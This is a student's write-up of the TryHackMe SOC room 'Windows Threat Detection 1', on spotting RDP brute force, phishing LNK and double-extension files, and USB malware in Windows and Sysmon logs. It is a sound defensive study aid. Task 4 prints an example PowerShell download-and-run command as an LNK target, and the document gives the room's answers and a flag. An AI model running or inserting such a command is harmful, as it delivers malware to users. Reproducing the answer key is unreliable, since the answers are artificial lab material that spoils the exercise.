<!-- viz:banner -->
<p align="center">
  <img src="../../../../../assets/banners/tryhackme-modules-soc-level-1-09-windows-security-monitoring-02-windows-threat-detection-1.svg" alt="Windows Threat Detection 1 banner" width="100%">
</p>
<!-- /viz:banner -->

# TryHackMe Room: Windows Threat Detection 1

**Path:** SOC Level 1  
**Module Type:** Concept + Practical (Initial Access Detection)  
**Difficulty:** Intermediate  
**Status:** Completed  

<!-- viz:icons -->
<p align="center">
  <a href="https://tryhackme.com/room/windowsthreatdetection1"><img src="https://cdn-images.tryhackme.com/room-icons/678ecc92c80aa206339f0f23-1748645184305" width="110" alt="Windows Threat Detection 1 room icon"></a>
</p>
<p align="center">
  <a href="https://tryhackme.com/room/windowsthreatdetection1"><img src="https://img.shields.io/badge/TryHackMe-Open%20room-c11111?style=for-the-badge" alt="TryHackMe: Open room"></a>
  <img src="https://img.shields.io/badge/Difficulty-Medium-d97706?style=for-the-badge" alt="Difficulty: Medium">
</p>
<!-- /viz:icons -->

---

# Summary

This room detects **Initial Access** on Windows using event logs: exposed RDP, phishing attachments and infected USB drives.

It covers:

- Exposed services and user-driven methods
- RDP brute force
- Misleading extensions and LNK files
- Sysmon chains for downloads
- USB delivered malware

> Every breach has a **front door**, and it usually leaves a log

My earlier module on what happens before this is [Windows Logging for SOC](../01-Windows-Logging-for-SOC).

---

# Rooms in This Module

| Order | Section | Primary Focus | Status |
|------|--------|--------------|--------|
| 1 | Introduction | Room goals | ✔ |
| 2 | Intro to Initial Access | MITRE techniques | ✔ |
| 3 | Initial Access via RDP | Brute force | ✔ |
| 4 | Initial Access via Phishing | Attachments | ✔ |
| 5 | Continuing Phishing | Detection chain | ✔ |
| 6 | Initial Access via USB | Removable media | ✔ |
| 7 | Conclusion | Recap | ✔ |

---

# Key Concepts Covered

- T1133, T1190, T1566, T1091
- RDP logon analysis
- Double extensions and LNK targets
- Process parents as evidence

---

<!-- viz:diagram -->
# At a Glance

```mermaid
flowchart LR
    n0("RDP exposed")
    n1("Initial access")
    n2("Phishing attachment")
    n3("USB")
    n4("Process tree evidence")
    n0 --> n1
    n2 --> n1
    n3 --> n1
    n1 --> n4
    classDef c0 fill:#8250df,stroke:#4c2889,stroke-width:2px,color:#ffffff
    classDef c1 fill:#1f6feb,stroke:#0b3d91,stroke-width:2px,color:#ffffff
    classDef c2 fill:#0e8a8a,stroke:#075e5e,stroke-width:2px,color:#ffffff
    classDef c3 fill:#2ea44f,stroke:#165c2b,stroke-width:2px,color:#ffffff
    classDef c4 fill:#bf8700,stroke:#7d5800,stroke-width:2px,color:#ffffff
    classDef c5 fill:#d1242f,stroke:#82071e,stroke-width:2px,color:#ffffff
    class n0 c0
    class n1 c2
    class n2 c0
    class n3 c0
    class n4 c5
```

```mermaid
%%{init: {"theme": "base", "themeVariables": {"git0": "#111827", "gitBranchLabel0": "#ffffff", "cScale0": "#6d28d9", "cScaleLabel0": "#ffffff", "cScaleInv0": "#6d28d9", "cScale1": "#1d4ed8", "cScaleLabel1": "#ffffff", "cScaleInv1": "#1d4ed8", "cScale2": "#0f766e", "cScaleLabel2": "#ffffff", "cScaleInv2": "#0f766e", "cScale3": "#15803d", "cScaleLabel3": "#ffffff", "cScaleInv3": "#15803d", "cScale4": "#a16207", "cScaleLabel4": "#ffffff", "cScaleInv4": "#a16207", "cScale5": "#c2410c", "cScaleLabel5": "#ffffff", "cScaleInv5": "#c2410c", "cScale6": "#b91c1c", "cScaleLabel6": "#ffffff", "cScaleInv6": "#b91c1c", "cScale7": "#be185d", "cScaleLabel7": "#ffffff", "cScaleInv7": "#be185d", "cScale8": "#7e22ce", "cScaleLabel8": "#ffffff", "cScaleInv8": "#7e22ce", "cScale9": "#4338ca", "cScaleLabel9": "#ffffff", "cScaleInv9": "#4338ca", "cScale10": "#0369a1", "cScaleLabel10": "#ffffff", "cScaleInv10": "#0369a1", "cScale11": "#4d7c0f", "cScaleLabel11": "#ffffff", "cScaleInv11": "#4d7c0f"}}}%%
mindmap
  root((Windows Threat Detection 1))
    Introduction
      Room goals
    Intro to Initial Access
      MITRE techniques
    Initial Access via RDP
      Brute force
    Initial Access via Phishing
      Attachments
    Continuing Phishing
      Detection chain
    Initial Access via USB
      Removable media
    Conclusion
      Recap
```

---
<!-- /viz:diagram -->

# Room Notes & Task Breakdown

---

## Task 2: Intro to Initial Access

**Room Objective:**  
Group the ways attackers get in.

---

### Key Learning

- Two routes: **exposed services** and **user driven** methods
- Exposed services are scanned automatically
- User driven methods need a person to act

---

| Group | Technique |
|------|-----------|
| Exposed services | T1133 External Remote Services, T1190 Exploit Public-Facing Application |
| User driven | T1566 Phishing, T1091 Replication Through Removable Media |

---

Exposed services are found by automated scanning within minutes of going online. User driven methods reach machines that are not exposed at all, because the person carries the payload in by opening or plugging in something.

---

### Q1: Which MITRE technique ID describes Initial Access via a vulnerable mail server?

`T1190`

> [!NOTE]
> **Explanation:**  
> The server is public facing and exploited directly.

---

### Q2: Which Initial Access method relies on a user opening a malicious email attachment?

`Phishing`

> [!NOTE]
> **Explanation:**  
> The user performs the action for the attacker.

---

### Insight

> [!TIP]
> Not being internet facing does not make a laptop safe

---

### Common Struggles

> [!WARNING]
> - Mixing up T1133 and T1190

---

## Task 3: Initial Access via RDP

**Room Objective:**  
Detect a brute force against exposed RDP.

---

### Key Learning

- Brute force shows as many 4625 events from outside
- The breach is the 4624 that follows

---

The scenario: RDP exposed for weekend access with a weak Administrator password.

1. Filter 4625, logon types 3 and 10, from external IPs
2. Switch to 4624 to find the success
3. Take the Logon ID of the type 10 login
4. Search Sysmon for that Logon ID to see what was run

Log file: `RDP Case\RDP-Security.evtx`.

---

Bots try common names such as Administrator first. Once the successful type 10 logon is found, its Logon ID opens the rest of the story in Sysmon.

---

### Q1: Which user seems to be most actively brute-forced by botnets?

`Administrator`

> [!NOTE]
> **Explanation:**  
> It appears most among the failed logons.

---

### Q2: Which IP managed to breach the host via RDP (Logon Type 10)?

`203.205.34.107`

> [!NOTE]
> **Explanation:**  
> The source of the successful interactive login.

---

### Q3: Can you get the real Workstation Name (hostname) of the threat actor?

`DESKTOP-QNBC4UU`

> [!NOTE]
> **Explanation:**  
> Read from the logon details of the attacker's session.

---

### Insight

> [!TIP]
> Exposed RDP with a weak password is a matter of time

---

### Common Struggles

> [!WARNING]
> - Stopping at the brute force and not checking for success

---

## Task 4: Initial Access via Phishing

**Room Objective:**  
See how attachments disguise themselves.

---

### Key Learning

- Hidden extensions and shortcuts disguise execution
- An LNK's Target field is the real command

---

- `.com`, `.scr` and `.cpl` files are executables, though users trust them more than `.exe`
- Windows hides known extensions, so `invoice.pdf.exe` appears as `invoice.pdf`
- An **LNK** shortcut can hold any command in its Target field and wear any icon

```text
powershell.exe -c ... DownloadFile(<url>, 'C:\ProgramData\r.exe'); start C:\ProgramData\r.exe
```

Check an LNK through Properties → Shortcut before trusting it.

---

The disguise works on what Windows shows the user. Turning on file extensions and checking shortcut properties removes most of the illusion.

---

### Q1: Run the www.skype.com file from the Phishing Case 1 folder, which flag do you get?

`THM{misleading_extension}`

> [!NOTE]
> **Explanation:**  
> It looks like a web address but is a program. Run only inside the lab VM.

---

### Q2: From which URL does the malicious LNK download the next stage malware?

`http://wp16.hqywlqpa.thm:8000/cgi-bin/f`

> [!NOTE]
> **Explanation:**  
> Read from the shortcut's target.

---

### Q3: What is the name of the double-extension file you see there?

`best-cat.jpg.exe`

> [!NOTE]
> **Explanation:**  
> An executable posing as a picture.

---

### Insight

> [!TIP]
> The icon is chosen by the attacker

---

### Common Struggles

> [!WARNING]
> - Trusting `.com` because it looks like a web address

---

## Task 5: Continuing Phishing Topic

**Room Objective:**  
Rebuild a phishing chain from Sysmon.

---

### Key Learning

- Rebuild: browser, download, extract, execute, connect
- Archive creation and extraction are separate events
- Match them by path and process

---

| Step | Sysmon event |
|-----|--------------|
| Browser starts | 1 |
| Archive appears in Downloads | 11 |
| Archive is extracted | 11 |
| User runs the file (parent `explorer.exe`) | 1 |

LNK launches leave little trace of the shortcut itself: it looks as if `explorer.exe` started PowerShell. The earlier file creation event in Downloads is what shows where it came from.

---

Sysmon records each step as a separate event, so the chain is assembled by file path and process ID.

---

### Q1: Which file did the user download via the web browser?

`C:\Users\Administrator\Downloads\top-cats.zip`

> [!NOTE]
> **Explanation:**  
> File creation event by the browser.

---

### Q2: In which folder did the user unarchive the suspicious file?

`C:\Users\Administrator\Pictures`

> [!NOTE]
> **Explanation:**  
> Path of the extracted file.

---

### Q3: What is the process ID of the launched phishing malware?

`5484`

> [!NOTE]
> **Explanation:**  
> From its process creation event.

---

### Q4: Which malicious domain did the malware try to connect to?

`rjj.store`

> [!NOTE]
> **Explanation:**  
> DNS query made by that process.

---

### Insight

> [!TIP]
> The download event explains how an LNK arrived

---

### Common Struggles

> [!WARNING]
> - Missing the extraction step between download and execution

---

## Task 6: Initial Access via USB

**Room Objective:**  
Detect execution from removable media.

---

### Key Learning

- Execution from a removable drive letter
- Works without internet access

---

USB attacks need no internet and get past the firewall. Common tricks are a fake `RECOVERY.lnk`, an executable wearing a folder icon, and double-extension copies of real files. The launch looks like phishing (parent `explorer.exe`), but the image path on a drive such as `E:\` gives it away.

Log file: `USB Case\USB-Sysmon.evtx`.

---

### Q1: Which USB file was launched by the user?

`E:\Open Sandisk 4GB USB.exe`

> [!NOTE]
> **Explanation:**  
> A program named to look like the way to open the drive.

---

### Q2: Which suspicious file did the malware drop to the disk?

`C:\Users\Public\Documents\winupdate.exe`

> [!NOTE]
> **Explanation:**  
> A public folder and a name that imitates an update.

---

### Q3: To which other USB did the malware propagate?

`F:`

> [!NOTE]
> **Explanation:**  
> The malware wrote a copy to this drive.

---

### Insight

> [!TIP]
> The parent process and the file path often say more than the file name

---

### Common Struggles

> [!WARNING]
> - Stopping at the first suspicious event instead of finding how the file arrived
> - Mistaking an LNK launch for a user typing PowerShell
> - Not having file extensions visible

---

# Tools / Technologies Introduced

- Event Viewer
- Sysmon

---

# Initial Access Cheat Sheet

| Method | Evidence |
|-------|----------|
| RDP | 4625 burst, then 4624 type 10 |
| Phishing | Browser, file create, `explorer.exe` launch |
| LNK | LNK in Downloads, then `explorer.exe` to PowerShell |
| USB | Image path on a removable drive |

---

# Reflection

Three very different entry points ended in the same kind of evidence: a logon or a process with a story behind it.

> **Delivery → Execution → Connection**

### From a SOC / DFIR POV

> [!IMPORTANT]
> - Take RDP off the internet or put it behind a VPN with MFA
> - Search the whole estate for the same attachment or domain
> - Collect the USB device as evidence and check where else it was used
